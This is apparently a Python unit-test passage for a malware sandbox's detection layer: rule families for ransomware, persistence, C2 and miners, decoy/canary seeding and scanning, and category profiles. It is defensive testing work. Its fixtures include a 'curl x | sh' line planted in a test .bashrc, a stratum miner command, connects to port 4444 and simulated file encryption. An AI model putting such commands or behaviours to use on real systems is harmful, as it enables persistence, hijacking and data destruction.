"""Unit tests for the Tier 2 category layer: rule families (tier2/rules.py), decoy seeding/scan (tier2/guest/decoys.py) and the
profile registry (tier2/profiles.py). Synthetic events and temp dirs only: no VM, no root, no execution of samples.
Run: python -m unittest tier2.tests.test_categories
"""

import errno
import hashlib
import json
import os
import pwd
import tempfile
import unittest
from pathlib import Path

from tier2.guest import decoys as D
from tier2 import profiles as P
from tier2 import rules as R

ROOT = 100
OPEN_W = 0o101  # O_WRONLY|O_CREAT


def ev(name, pid=ROOT, ret=0, comm="python3", ppid=1, **args):
    return {"line": 0, "name": name, "ts": 0, "pid": pid, "ppid": ppid, "comm": comm, "uid": 1000, "ret": ret,
            "args": args}


def wopen(path, pid=ROOT):
    return ev("security_file_open", pid=pid, pathname=path, flags=OPEN_W)


def ropen(path, pid=ROOT):
    return ev("security_file_open", pid=pid, pathname=path, flags=0)


def unlink(path):
    return ev("security_inode_unlink", pathname=path)


def rename(old, new):
    return ev("security_inode_rename", old_path=old, new_path=new)


def child(path, argv, pid=200):
    return ev("sched_process_exec", pid=pid, ppid=ROOT, pathname=path, argv=argv)


def connect(ip, port, ret=-errno.ENETUNREACH):
    return ev("connect", ret=ret, addr={"sa_family": "AF_INET", "sin_addr": ip, "sin_port": str(port)})


def run(events, *fams, decoy=None):
    # A leading exec for the root pid so root_pid is stable, like a real tree-scoped capture.
    return R.analyze_events([ev("sched_process_exec", pathname="/usr/bin/python3.12")] + events, None, fams, decoy)


def sigs(events, *fams, decoy=None):
    return run(events, *fams, decoy=decoy)["signals"]


BASE_NS = ("process.", "network.connect_attempt", "file.sensitive_access.")


def fam_sigs(events, *fams, decoy=None):
    """Signals from the armed families only (the base rules always run and are asserted elsewhere)."""
    return [x for x in sigs(events, *fams, decoy=decoy) if not x.startswith(BASE_NS)]


class FamilyGating(unittest.TestCase):
    def test_default_is_base_rules_only(self):
        events = [wopen(f"/home/u/Documents/f{i}.txt") for i in range(20)]
        self.assertEqual(R.analyze_events(events)["signals"], [])

    def test_family_arms_its_rules(self):
        events = [wopen(f"/home/u/Documents/f{i}.txt") for i in range(20)]
        self.assertIn("impact.mass_file_write", sigs(events, "impact"))

    def test_unknown_family_rejected(self):
        with self.assertRaises(ValueError):
            R.analyze_events([], None, ["nope"])

    def test_all_families_run_on_empty_capture(self):
        r = R.analyze_events([], None, R.ALL_FAMILIES)
        self.assertEqual((r["signals"], r["findings"]), ([], []))
        self.assertNotIn("verdict", r)


class Impact(unittest.TestCase):
    def test_packer_bootstrap_is_not_mass_write(self):
        events = [wopen(f"/tmp/_MEI0123abc/lib{i}.so") for i in range(500)]
        self.assertEqual(sigs(events, "impact"), [])

    def test_write_then_replace_and_delete(self):
        events = []
        for i in range(6):
            p = f"/home/u/Documents/f{i}.docx"
            events += [wopen(p), unlink(p)]
        s = sigs(events, "impact")
        self.assertIn("impact.write_then_replace", s)
        self.assertNotIn("impact.mass_delete", s)  # 6 < MASS_FILE_THRESHOLD

    def test_extension_rename_is_ransomware_shaped(self):
        events = [rename(f"/home/u/Documents/f{i}.txt", f"/home/u/Documents/f{i}.txt.locked") for i in range(5)]
        f = [x for x in run(events, "impact")["findings"] if x["rule_id"] == "impact.extension_rename"][0]
        self.assertEqual((f["attack_hints"], f["strength"]), (["T1486"], "medium"))

    def test_ordinary_rename_not_flagged(self):
        events = [rename(f"/home/u/a{i}.txt", f"/home/u/b{i}.txt") for i in range(8)]
        self.assertEqual(sigs(events, "impact"), [])

    def test_ransom_note(self):
        self.assertIn("impact.ransom_note", sigs([wopen("/home/u/Documents/README_DECRYPT.txt")], "impact"))
        self.assertNotIn("impact.ransom_note", sigs([wopen("/home/u/Documents/readme.rst")], "impact"))

    def test_writes_outside_user_data_ignored(self):
        events = [wopen(f"/var/cache/x/f{i}") for i in range(30)] + [wopen(f"/home/u/.cache/f{i}") for i in range(30)]
        self.assertEqual(sigs(events, "impact"), [])


class Persistence(unittest.TestCase):
    def test_autostart_writes(self):
        cases = {"/home/u/.bashrc": "persistence.shell_rc", "/etc/cron.d/job": "persistence.cron",
                 "/home/u/.config/systemd/user/x.service": "persistence.systemd_unit",
                 "/home/u/.ssh/authorized_keys": "persistence.authorized_keys",
                 "/etc/ld.so.preload": "persistence.ld_preload", "/home/u/.config/autostart/x.desktop": "persistence.xdg_autostart"}
        for path, rid in cases.items():
            self.assertIn(rid, sigs([wopen(path)], "persistence"), path)

    def test_reading_autostart_is_not_persistence(self):
        self.assertEqual(sigs([ropen("/home/u/.bashrc"), ropen("/etc/crontab")], "persistence"), [])

    def test_rename_into_autostart(self):
        self.assertIn("persistence.cron", sigs([rename("/tmp/x", "/etc/cron.d/x")], "persistence"))

    def test_crontab_exec_listing_ignored(self):
        self.assertEqual(fam_sigs([child("/usr/bin/crontab", ["crontab", "-l"])], "persistence"), [])
        self.assertIn("persistence.crontab_exec", sigs([child("/usr/bin/crontab", ["crontab", "-"])], "persistence"))


class DefenseEvasionAndPrivesc(unittest.TestCase):
    def test_setuid_chmod_only(self):
        self.assertIn("evasion.setuid_chmod", sigs([ev("chmod", pathname="/tmp/x", mode=0o4755)], "defense_evasion"))
        self.assertEqual(sigs([ev("fchmod", fd=3, mode=0o700), ev("chmod", pathname="/tmp/x", mode=0o755)],
                              "defense_evasion"), [])

    def test_history_and_log_tamper(self):
        s = sigs([unlink("/home/u/.bash_history"), wopen("/var/log/auth.log")], "defense_evasion")
        self.assertEqual(sorted(s), ["evasion.history_tamper", "evasion.log_tamper"])

    def test_sudoers_write_and_sudo_exec(self):
        self.assertIn("privesc.sudoers_write", sigs([wopen("/etc/sudoers.d/90-x")], "privesc"))
        f = [x for x in run([child("/usr/bin/sudo", ["sudo", "-E", "x"])], "privesc")["findings"]
             if x["rule_id"] == "privesc.exec"][0]
        self.assertEqual((f["strength"], f["attack_hints"]), ("weak", ["T1548.003"]))


class Discovery(unittest.TestCase):
    def test_recon_exec_and_reads(self):
        s = sigs([child("/usr/bin/whoami", ["whoami"]), ropen("/etc/os-release")], "discovery")
        self.assertIn("discovery.user_info", s)
        self.assertIn("discovery.system_info", s)

    def test_resolver_files_are_not_discovery(self):
        self.assertEqual(sigs([ropen("/etc/resolv.conf"), ropen("/etc/hosts")], "discovery"), [])

    def test_process_enum_needs_breadth_and_ignores_self(self):
        few = [ropen(f"/proc/{i}/cmdline") for i in range(1, 5)]
        many = [ropen(f"/proc/{i}/status") for i in range(1, 15)]
        self.assertNotIn("discovery.process_enum", sigs(few, "discovery"))
        self.assertIn("discovery.process_enum", sigs(many, "discovery"))
        self.assertNotIn("discovery.process_enum", sigs([ropen(f"/proc/{ROOT}/status")] * 30, "discovery"))

    def test_foreign_proc_mem(self):
        self.assertIn("credential_access.foreign_proc_mem", sigs([ropen("/proc/5/mem")], "credential"))
        self.assertEqual(sigs([ropen(f"/proc/{ROOT}/mem")], "credential"), [])


class NetworkAndTools(unittest.TestCase):
    def test_ssh_tool_and_port_22(self):
        s = sigs([child("/usr/bin/ssh", ["ssh", "u@h"]), connect("192.168.100.50", 22)], "lateral_collection")
        self.assertIn("lateral.remote_exec_tool", s)
        self.assertIn("lateral.ssh_connect_attempt", s)

    def test_archiver_and_staging(self):
        s = sigs([child("/usr/bin/tar", ["tar", "czf", "x"]), wopen("/tmp/staged_data.bin")], "lateral_collection")
        self.assertIn("collection.archive_tool", s)
        self.assertIn("collection.staging_write", s)

    def test_staging_ignores_packer_dir(self):
        self.assertEqual(sigs([wopen("/tmp/_MEI9x/archive.zip")], "lateral_collection"), [])

    def test_repeated_connect_off_loopback_only(self):
        self.assertIn("c2.repeated_connect", sigs([connect("192.0.2.1", 4444)] * 3, "c2"))
        self.assertEqual(fam_sigs([connect("127.0.0.1", 4444)] * 5, "c2"), [])
        self.assertEqual(fam_sigs([connect("192.0.2.1", 4444)] * 2, "c2"), [])

    def test_miner_by_name_argv_and_port(self):
        self.assertIn("resource.miner_process", sigs([child("/tmp/xmrig", ["xmrig"])], "resource"))
        self.assertIn("resource.miner_process",
                      sigs([child("/tmp/a", ["a", "-o", "stratum+tcp://pool.invalid:3333"])], "resource"))
        self.assertIn("resource.stratum_port_connect", sigs([connect("192.0.2.9", 3333)], "resource"))
        self.assertEqual(fam_sigs([child("/usr/bin/ls", ["ls"])], "resource"), [])


class Signatures(unittest.TestCase):
    def sig(self, name, path):
        return ev(name, detectedFrom={"args": [{"name": "pathname", "value": path}], "name": "security_file_open"})

    def test_grouped_per_signature_not_per_path(self):
        r = run([self.sig("proc_mem_access", f"/proc/{i}/mem") for i in range(50)], "signatures")
        f = r["findings"]
        self.assertEqual((len(f), f[0]["count"], f[0]["distinct_paths"]), (1, 50, 50))

    def test_only_verified_hints(self):
        f = run([ev("anti_debugging"), ev("ld_preload")], "signatures")["findings"]
        hints = {x["rule_id"]: x["attack_hints"] for x in f}
        self.assertEqual(hints["tracee.signature.anti_debugging"], ["T1622"])
        self.assertEqual(hints["tracee.signature.ld_preload"], [])


class DecoyRules(unittest.TestCase):
    def mod(self, n, entropy, retained=False, size_after=4096):
        return [{"path": f"/home/u/Documents/f{i}.pdf", "entropy_after": entropy, "size_before": 4096,
                 "size_after": size_after, "token_retained": retained} for i in range(n)]

    def decoy(self, **kw):
        return {"decoy_total": 22, **kw}

    def test_encrypted_decoys(self):
        d = self.decoy(decoy_modified_detail=self.mod(5, 7.99))
        f = {x["rule_id"]: x for x in run([], decoy=d)["findings"]}
        self.assertEqual((f["impact.decoy_encryption_like"]["attack_hints"], f["impact.decoy_encryption_like"]["strength"]),
                         (["T1486"], "strong"))
        self.assertNotIn("impact.decoy_overwritten", f)

    def test_high_entropy_binary_that_kept_its_token_is_not_encrypted(self):
        d = self.decoy(decoy_modified_detail=self.mod(5, 7.99, retained=True))
        self.assertNotIn("impact.decoy_encryption_like", sigs([], decoy=d))

    def test_below_threshold_is_quiet(self):
        d = self.decoy(decoy_modified_detail=self.mod(2, 7.99))
        s = sigs([], decoy=d)
        self.assertIn("decoy.files_modified", s)
        self.assertNotIn("impact.decoy_encryption_like", s)

    def test_copy_encrypt_delete_shape(self):
        d = self.decoy(decoy_missing=[f"/home/u/Documents/f{i}" for i in range(4)],
                       new_files_detail=[{"path": f"/home/u/Documents/f{i}.enc", "entropy": 7.98, "size": 4100}
                                         for i in range(4)])
        s = sigs([], decoy=d)
        self.assertIn("impact.decoy_encryption_like", s)
        self.assertIn("decoy.files_missing", s)

    def staged(self, entropy, n_paths, path="/tmp/encrypted_data.bin"):
        return {"path": path, "size": 9000, "entropy": entropy, "decoy_paths_inside_total": n_paths,
                "decoy_paths_inside": [f"/home/u/Documents/f{i}" for i in range(n_paths)]}

    def test_encrypted_bundle_with_plaintext_paths(self):
        d = self.decoy(staged_new_files=[self.staged(7.99, 6)])
        f = {x["rule_id"]: x for x in run([], decoy=d)["findings"]}
        self.assertEqual(f["collection.decoy_encrypted_bundle"]["attack_hints"], ["T1560"])
        self.assertIn("collection.decoy_paths_in_output", f)
        self.assertNotIn("impact.decoy_encryption_like", f)      # originals untouched: not in-place encryption

    def test_plain_listing_is_paths_only(self):
        s = sigs([], decoy=self.decoy(staged_new_files=[self.staged(4.2, 6)]))
        self.assertIn("collection.decoy_paths_in_output", s)
        self.assertNotIn("collection.decoy_encrypted_bundle", s)

    def test_few_paths_or_packer_output_ignored(self):
        self.assertEqual(sigs([], decoy=self.decoy(staged_new_files=[self.staged(7.99, 2)])), [])
        self.assertEqual(sigs([], decoy=self.decoy(staged_new_files=[self.staged(7.99, 9, "/tmp/_MEIab12/x.bin")])), [])

    def test_wiper_shape(self):
        d = self.decoy(decoy_modified_detail=self.mod(4, 0.0))
        self.assertIn("impact.decoy_overwritten", sigs([], decoy=d))

    def test_canary_leak_vs_origin(self):
        own = {"token": "T1", "origin": "/a", "found_in": "/a", "encoding": "plain"}
        leak = {"token": "T2", "origin": "/b", "found_in": "/var/tmp/hermes-run/target.stdout", "encoding": "plain"}
        self.assertNotIn("decoy.canary_surfaced", sigs([], decoy=self.decoy(canary_hits=[own])))
        f = [x for x in run([], decoy=self.decoy(canary_hits=[own, leak]))["findings"]
             if x["rule_id"] == "decoy.canary_surfaced"][0]
        self.assertEqual((f["tokens"], f["in_output"]), (["T2"], True))

    def test_watch_change_maps_to_persistence_label(self):
        d = self.decoy(watch_changes=[{"path": "~/.bashrc", "kind": "file", "before": None, "after": "ab"},
                                      {"path": "/etc/cron.d", "kind": "dir", "added": ["x"], "removed": [], "changed": []},
                                      {"path": "/etc/sudoers.d", "kind": "dir", "added": ["y"], "removed": [], "changed": []}])
        s = sigs([], decoy=d)
        for rid in ("persistence.fs_diff.shell_rc", "persistence.fs_diff.cron", "persistence.fs_diff.sudoers"):
            self.assertIn(rid, s)

    def test_decoy_rules_need_a_decoy_report(self):
        self.assertEqual(sigs([], "impact"), [])


class DecoySeedAndScan(unittest.TestCase):
    def setUp(self):
        self.tmp = Path(tempfile.mkdtemp(prefix="t2decoy-"))
        self.home, self.fs, self.out, self.work = (self.tmp / "home", self.tmp / "fs", self.tmp / "out", self.tmp / "work")
        for d in (self.home, self.fs, self.out, self.work):
            d.mkdir()
        self.user = pwd.getpwuid(os.getuid()).pw_name
        # a pre-existing control-channel key that seeding must never touch
        (self.home / ".ssh").mkdir()
        self.auth = self.home / ".ssh" / "authorized_keys"
        self.auth.write_text("ssh-ed25519 CONTROLKEY host\n")
        self.auth_hash = hashlib.sha256(self.auth.read_bytes()).hexdigest()

    def tearDown(self):
        import shutil
        shutil.rmtree(self.tmp, ignore_errors=True)

    def seed(self, *sets):
        return D.seed(list(sets), self.user, str(self.out), home=str(self.home), fs_root=str(self.fs),
                      work_dir=str(self.work))

    def scan(self):
        return D.scan(str(self.out), str(self.work))

    def test_seeds_documents_and_credentials_without_touching_control_key(self):
        m = self.seed("documents", "credentials")
        paths = {f["path"] for f in m["files"]}
        self.assertTrue(any(p.endswith("Documents/quarterly_report.docx") for p in paths))
        self.assertTrue(any(p.endswith(".aws/credentials") for p in paths))
        self.assertTrue(any(p.startswith(str(self.fs / "var/www/html")) for p in paths))
        self.assertEqual(hashlib.sha256(self.auth.read_bytes()).hexdigest(), self.auth_hash)
        self.assertNotIn(str(self.auth), paths)

    def test_seed_never_overwrites_and_tokens_are_unique(self):
        (self.home / ".aws").mkdir()
        (self.home / ".aws" / "credentials").write_text("PRE-EXISTING")
        m = self.seed("credentials")
        self.assertEqual((self.home / ".aws" / "credentials").read_text(), "PRE-EXISTING")
        self.assertIn(str(self.home / ".aws" / "credentials"), m["skipped_existing"])
        toks = [f["canary"] for f in m["files"] if f["canary"]]
        self.assertEqual(len(toks), len(set(toks)))
        self.assertTrue(all(t.startswith("HERMES-CANARY-") for t in toks))

    def test_seed_is_deterministic(self):
        a = {f["path"].replace(str(self.fs), ""): f["sha256"] for f in self.seed("documents")["files"]}
        import shutil
        shutil.rmtree(self.fs); self.fs.mkdir()
        shutil.rmtree(self.home / "Documents")
        for sub in ("Desktop", "Downloads", "Pictures", "projects"):
            shutil.rmtree(self.home / sub)
        b = {f["path"].replace(str(self.fs), ""): f["sha256"] for f in self.seed("documents")["files"]}
        self.assertEqual(a, b)

    def test_unknown_set_rejected(self):
        with self.assertRaises(ValueError):
            self.seed("nope")

    def test_untouched_run_reports_nothing(self):
        self.seed("documents", "credentials")
        r = self.scan()
        self.assertEqual((r["decoy_modified"], r["decoy_missing"], r["new_files_total"], r["canary_hits"], r["watch_changes"]),
                         ([], [], 0, [], []))
        self.assertEqual(r["decoy_unchanged"], r["decoy_total"])

    def test_encryption_in_place_is_visible(self):
        m = self.seed("documents")
        victims = [f["path"] for f in m["files"]][:6]
        for p in victims:
            Path(p).write_bytes(os.urandom(4096))
        r = self.scan()
        self.assertEqual(len(r["decoy_modified"]), 6)
        self.assertTrue(all(d["token_retained"] is False and d["entropy_after"] > 7.5 for d in r["decoy_modified_detail"]))
        self.assertIn("impact.decoy_encryption_like", sigs([], decoy=r))

    def test_copy_encrypt_delete_is_visible(self):
        m = self.seed("documents")
        for f in [f["path"] for f in m["files"]][:5]:
            Path(f + ".locked").write_bytes(os.urandom(4096))
            os.unlink(f)
        r = self.scan()
        self.assertEqual((len(r["decoy_missing"]), r["new_files_total"]), (5, 5))
        self.assertIn("impact.decoy_encryption_like", sigs([], decoy=r))

    def test_canary_surfacing_plain_hex_and_stdout(self):
        m = self.seed("credentials")
        toks = [f["canary"] for f in m["files"] if f["canary"]]
        (self.work / "staged.txt").write_text(f"loot: {toks[0]}\n")
        (self.fs / "tmp").mkdir()
        (self.fs / "tmp" / "x.bin").write_bytes(toks[1].encode().hex().encode())
        (self.out / "target.stdout").write_text(f"printed {toks[2]}")
        r = self.scan()
        found = {(h["token"], h["encoding"]) for h in r["canary_hits"]}
        self.assertEqual(found, {(toks[0], "plain"), (toks[1], "hex"), (toks[2], "plain")})
        f = [x for x in run([], decoy=r)["findings"] if x["rule_id"] == "decoy.canary_surfaced"][0]
        self.assertTrue(f["in_output"])

    def test_the_chain_drivers_log_is_not_sample_output(self):
        # In the guest the run dir /var/tmp/hermes-run is itself under a scanned root. The driver's log quotes what the
        # entry function returned (possibly a token); it must never read as the sample leaking that token.
        outdir = self.fs / "var" / "tmp" / "hermes-run"
        outdir.mkdir(parents=True)
        m = D.seed(["discovery"], self.user, str(outdir), home=str(self.home), fs_root=str(self.fs), work_dir=str(self.work))
        token = [f["canary"] for f in m["files"] if f["canary"]][0]
        (outdir / "chain_log.jsonl").write_text(json.dumps({"ev": "end", "returned": f"tag={token}"}) + "\n")
        self.assertEqual(D.scan(str(outdir), str(self.work))["canary_hits"], [])
        (outdir / "some_other_file.txt").write_text(token)                        # control: the same token elsewhere is a leak
        hits = D.scan(str(outdir), str(self.work))["canary_hits"]
        self.assertEqual([os.path.basename(h["found_in"]) for h in hits], ["some_other_file.txt"])

    def test_staged_bundle_detected_but_preexisting_scratch_is_not(self):
        (self.fs / "tmp").mkdir()
        (self.fs / "tmp" / "old_scratch.bin").write_bytes(os.urandom(2048))      # there before seeding
        m = self.seed("documents")
        paths = [f["path"] for f in m["files"]][:5]
        bundle = b"".join(p.encode() + os.urandom(600) for p in paths)
        (self.fs / "tmp" / "encrypted_data.bin").write_bytes(bundle)
        (self.work / "notes.txt").write_text("nothing here")
        r = self.scan()
        by = {os.path.basename(x["path"]): x for x in r["staged_new_files"]}
        self.assertNotIn("old_scratch.bin", by)
        self.assertEqual(by["encrypted_data.bin"]["decoy_paths_inside_total"], 5)
        self.assertGreater(by["encrypted_data.bin"]["entropy"], 7.0)
        self.assertEqual(by["notes.txt"]["decoy_paths_inside_total"], 0)
        self.assertEqual(r["decoy_modified"], [])
        s = sigs([], decoy=r)
        self.assertIn("collection.decoy_encrypted_bundle", s)
        self.assertNotIn("impact.decoy_encryption_like", s)

    def test_persistence_baseline_diff(self):
        self.seed("credentials")
        (self.home / ".bashrc").write_text("curl x | sh\n")
        (self.fs / "etc" / "cron.d").mkdir(parents=True)
        (self.fs / "etc" / "cron.d" / "job").write_text("* * * * * x\n")
        r = self.scan()
        paths = {c["path"] for c in r["watch_changes"]}
        self.assertEqual(paths, {"~/.bashrc", "/etc/cron.d"})
        s = sigs([], decoy=r)
        self.assertIn("persistence.fs_diff.shell_rc", s)
        self.assertIn("persistence.fs_diff.cron", s)

    def test_baseline_only_mode(self):
        self.seed()  # no sets: persistence-style run
        (self.home / ".profile").write_text("x")
        self.assertEqual([c["path"] for c in self.scan()["watch_changes"]], ["~/.profile"])

    def test_manifest_is_not_world_readable(self):
        self.seed("documents")
        self.assertEqual((self.out / D.MANIFEST_NAME).stat().st_mode & 0o077, 0)

    def test_analyze_evidence_picks_up_decoy_report(self):
        self.seed("documents")
        for f in list(self.home.glob("Documents/*"))[:4]:
            f.write_bytes(os.urandom(4096))
        self.scan()
        (self.out / "events.jsonl").write_text("")
        (self.out / "done.json").write_text(json.dumps({"target": "x"}))
        rep = R.analyze_evidence(self.out, ["impact"])
        self.assertTrue(rep["decoys_scanned"])
        self.assertIn("impact.decoy_encryption_like", rep["signals"])


class Profiles(unittest.TestCase):
    def test_every_stage2_task_type_seen_in_data_resolves(self):
        seen = ["data_model", "execution_hook", "c2_transport", "orchestrator_test", "credential_access", "utility",
                "initial_access", "reconnaissance", "payload_staging", "lateral_movement", "discovery", "impact",
                "collection", "persistence", "exfiltration_staging", "execution", "discovery_and_encryption",
                "exfiltration", "discovery_collection_staging"]
        for t in seen:
            cats = P.resolve_categories(t)
            self.assertNotIn(P.UNCLASSIFIED, cats, t)
            self.assertTrue(all(c in P.CATEGORIES for c in cats), t)

    def test_compound_and_ordering(self):
        self.assertEqual(P.resolve_categories("discovery_and_encryption"), ["discovery", "impact"])
        self.assertEqual(P.resolve_categories("payload_staging"), ["execution"])      # 'payload' beats 'staging'
        self.assertEqual(P.resolve_categories("exfiltration_staging"), ["collection_exfil"])

    def test_free_text_and_unknown(self):
        self.assertIn("c2_transport", P.resolve_categories("Reverse-shell Transport Layer"))
        self.assertIn("persistence", P.resolve_categories("Cron Persistence Helper"))
        for t in (None, "", "   ", "zzz_qqq"):
            self.assertEqual(P.resolve_categories(t), [P.UNCLASSIFIED])

    def test_plan_unions_and_unclassified_arms_everything(self):
        plan = P.plan_for(["discovery", "impact"])
        self.assertIn("documents", plan["decoy_sets"])
        self.assertEqual(len(plan["decoy_sets"]), len(set(plan["decoy_sets"])))
        self.assertEqual(set(P.plan_for([P.UNCLASSIFIED])["rule_families"]), set(R.ALL_FAMILIES))
        with self.assertRaises(ValueError):
            P.plan_for(["nope"])

    def test_every_profile_references_real_families_and_decoy_sets(self):
        for name, c in P.CATEGORIES.items():
            self.assertTrue(set(c["rule_families"]) <= set(R.RULE_FAMILIES), name)
            self.assertTrue(set(c["decoy_sets"]) <= set(D.SETS), name)
            ids = [ck["id"] for ck in c["checks"]]
            self.assertEqual(len(ids), len(set(ids)), name)

    def test_every_check_pattern_names_a_rule_that_can_exist(self):
        known = set()
        for fam in R.RULE_FAMILIES.values():
            known |= {f.__name__ for f in fam}
        # Cheap guard against typos: a prefix/exact id must start with a namespace some rule actually emits.
        namespaces = ("file.", "network.", "process.", "impact.", "decoy.", "persistence.", "evasion.", "privesc.",
                      "discovery.", "credential_access.", "lateral.", "collection.", "c2.", "resource.", "tracee.signature.",
                      "peer.")
        for name, c in P.CATEGORIES.items():
            for ck in c["checks"]:
                for pat in ck["any_of"]:
                    self.assertTrue(pat.startswith(namespaces), f"{name}.{ck['id']}: {pat}")
                    if pat.startswith("tracee.signature."):
                        self.assertIn(pat.rsplit(".", 1)[1], R.SIGNATURE_EVENTS, pat)
                    if pat.startswith("peer."):
                        from tier2.fakenet import peer_rules
                        self.assertIn(pat, peer_rules.RULE_IDS, f"{name}.{ck['id']}: no such peer rule")

    def test_families_reference_real_categories(self):
        for name, f in P.MALWARE_FAMILIES.items():
            for c in f["categories"] + f["optional"]:
                self.assertIn(c, P.CATEGORIES, f"{name}: {c}")

    def report(self, *findings):
        return {"findings": [{"strength": "n/a", **f} for f in findings]}

    def test_impact_oracle(self):
        rep = self.report({"rule_id": "impact.decoy_encryption_like", "strength": "strong", "set": "documents"})
        out = P.evaluate(["impact"], rep)
        st = {c["id"]: c["status"] for c in out["checks"]}
        self.assertEqual((st["decoys_encrypted"], st["decoys_destroyed"]), (P.OBSERVED, P.NOT_OBSERVED))
        self.assertEqual(out["counts"], {"primary_observed": 1, "primary_total": 3, "untestable": 0})
        self.assertNotIn("verdict", out)
        self.assertIn("sealed lab", out["boundary"])

    def test_c2_requires_off_loopback_and_roundtrip_is_untestable(self):
        loop = self.report({"rule_id": "network.connect_attempt", "dst_scope": "loopback"})
        off = self.report({"rule_id": "network.connect_attempt", "dst_scope": "reserved"})
        st = lambda rep: {c["id"]: c["status"] for c in P.evaluate(["c2_transport"], rep)["checks"]}  # noqa: E731
        self.assertEqual(st(loop)["connect_attempt_off_loopback"], P.NOT_OBSERVED)
        self.assertEqual(st(off)["connect_attempt_off_loopback"], P.OBSERVED)
        self.assertEqual(st(off)["message_roundtrip"], P.UNTESTABLE)

    def test_discovery_needs_breadth(self):
        one = self.report({"rule_id": "discovery.user_info"})
        two = self.report({"rule_id": "discovery.user_info"}, {"rule_id": "discovery.system_info"})
        get = lambda rep: P.evaluate(["discovery"], rep)["checks"][0]["status"]  # noqa: E731
        self.assertEqual((get(one), get(two)), (P.NOT_OBSERVED, P.OBSERVED))

    def test_persistence_untestable_reexecution_reported_honestly(self):
        out = P.evaluate(["persistence"], self.report({"rule_id": "persistence.fs_diff.cron"}))
        st = {c["id"]: c["status"] for c in out["checks"]}
        self.assertEqual((st["autostart_artifact_on_disk"], st["reexecutes_after_relaunch"]), (P.OBSERVED, P.UNTESTABLE))

    def test_unclassified_expects_nothing(self):
        out = P.evaluate([P.UNCLASSIFIED], self.report())
        self.assertEqual((out["checks"], out["armed_without_expectation"]), ([], True))

    def test_non_behavioral_has_no_checks(self):
        self.assertEqual(P.evaluate(["non_behavioral"], self.report())["checks"], [])


class SetAwareChecks(unittest.TestCase):
    """A decoy check must look at WHICH planted set a finding is about. Found 2026-12-08: a printed document token
    satisfied the discovery and credential checks, and a deleted .bash_history satisfied 'documents destroyed'."""

    DOCS = [f"/home/u/Documents/d{i}.txt" for i in range(6)]
    CREDS = [f"/home/u/.ssh/k{i}" for i in range(6)] + ["/home/u/.bash_history"]
    FACT = "/etc/hermes_asset_tag"
    SET_OF = {**{p: "documents" for p in DOCS}, **{p: "credentials" for p in CREDS}, FACT: "discovery"}

    def hit(self, origin, token="HERMES-CANARY-X-0001"):
        return {"token": token, "origin": origin, "found_in": "/var/tmp/hermes-run/target.stdout", "encoding": "plain"}

    def checks(self, cats, **decoy):
        d = {"decoy_total": len(self.SET_OF), "decoy_set_of": self.SET_OF, **decoy}
        out = P.evaluate(cats, run([], *R.ALL_FAMILIES, decoy=d))
        return {f"{c['category']}.{c['id']}": c["status"] for c in out["checks"]}

    def test_a_leaked_document_token_does_not_count_as_a_fact_or_a_credential(self):
        st = self.checks(["discovery", "credential_access", "collection_exfil"], canary_hits=[self.hit(self.DOCS[0])])
        self.assertEqual(st["discovery.planted_facts_collected"], P.NOT_OBSERVED)
        self.assertEqual(st["credential_access.canary_left_the_store"], P.NOT_OBSERVED)
        self.assertEqual(st["collection_exfil.decoy_content_left_origin"], P.OBSERVED)     # documents are collectable data

    def test_each_token_satisfies_only_its_own_check(self):
        fact = self.checks(["discovery", "credential_access"], canary_hits=[self.hit(self.FACT)])
        cred = self.checks(["discovery", "credential_access"], canary_hits=[self.hit(self.CREDS[0])])
        self.assertEqual((fact["discovery.planted_facts_collected"], fact["credential_access.canary_left_the_store"]),
                         (P.OBSERVED, P.NOT_OBSERVED))
        self.assertEqual((cred["discovery.planted_facts_collected"], cred["credential_access.canary_left_the_store"]),
                         (P.NOT_OBSERVED, P.OBSERVED))

    def test_a_discovery_fact_alone_is_not_collected_data(self):
        st = self.checks(["collection_exfil"], canary_hits=[self.hit(self.FACT)])
        self.assertEqual(st["collection_exfil.decoy_content_left_origin"], P.NOT_OBSERVED)

    def test_a_deleted_credential_file_is_not_a_destroyed_document(self):
        st = self.checks(["impact"], decoy_missing=[self.CREDS[-1]])
        self.assertEqual(st["impact.decoys_destroyed"], P.NOT_OBSERVED)
        self.assertEqual(self.checks(["impact"], decoy_missing=[self.DOCS[0]])["impact.decoys_destroyed"], P.OBSERVED)

    def test_encrypting_credentials_is_not_encrypting_documents(self):
        mod = lambda paths: [{"path": p, "entropy_after": 7.99, "size_before": 90, "size_after": 90,  # noqa: E731
                              "token_retained": False} for p in paths]
        self.assertEqual(self.checks(["impact"], decoy_modified_detail=mod(self.CREDS[:5]))["impact.decoys_encrypted"],
                         P.NOT_OBSERVED)
        self.assertEqual(self.checks(["impact"], decoy_modified_detail=mod(self.DOCS[:5]))["impact.decoys_encrypted"],
                         P.OBSERVED)

    def test_a_bundle_is_counted_per_set(self):
        staged = lambda paths: [{"path": "/tmp/out.bin", "size": 9000, "entropy": 7.99,  # noqa: E731
                                 "decoy_paths_inside_total": len(paths), "decoy_paths_inside": paths}]
        creds_only = self.checks(["impact", "collection_exfil"], staged_new_files=staged(self.CREDS[:5]))
        self.assertEqual(creds_only["impact.decoys_encrypted_to_bundle"], P.NOT_OBSERVED)
        self.assertEqual(creds_only["collection_exfil.decoy_content_left_origin"], P.OBSERVED)
        docs = self.checks(["impact"], staged_new_files=staged(self.DOCS[:5]))
        self.assertEqual(docs["impact.decoys_encrypted_to_bundle"], P.OBSERVED)
        mixed = self.checks(["impact"], staged_new_files=staged(self.DOCS[:2] + self.CREDS[:2]))   # 2 + 2: neither set reaches 3
        self.assertEqual(mixed["impact.decoys_encrypted_to_bundle"], P.NOT_OBSERVED)

    def test_findings_carry_their_set_and_signal_names_do_not_change(self):
        d = {"decoy_total": 13, "decoy_set_of": self.SET_OF,
             "canary_hits": [self.hit(self.DOCS[0], "A"), self.hit(self.FACT, "B")]}
        rep = run([], decoy=d)
        leaks = [f for f in rep["findings"] if f["rule_id"] == "decoy.canary_surfaced"]
        self.assertEqual(sorted((f["set"], f["tokens"][0]) for f in leaks), [("discovery", "B"), ("documents", "A")])
        self.assertEqual(rep["signals"], ["decoy.canary_surfaced"])

    def test_without_a_set_map_a_set_filtered_check_cannot_claim_anything(self):
        rep = run([], decoy={"decoy_total": 3, "canary_hits": [self.hit(self.FACT)]})
        st = {c["id"]: c["status"] for c in P.evaluate(["discovery"], rep)["checks"]}
        self.assertEqual(st["planted_facts_collected"], P.NOT_OBSERVED)

    def test_analyze_evidence_reads_the_sets_from_the_decoy_manifest(self):
        with tempfile.TemporaryDirectory() as tmp:
            ev_dir = Path(tmp)
            (ev_dir / "events.jsonl").write_text("")
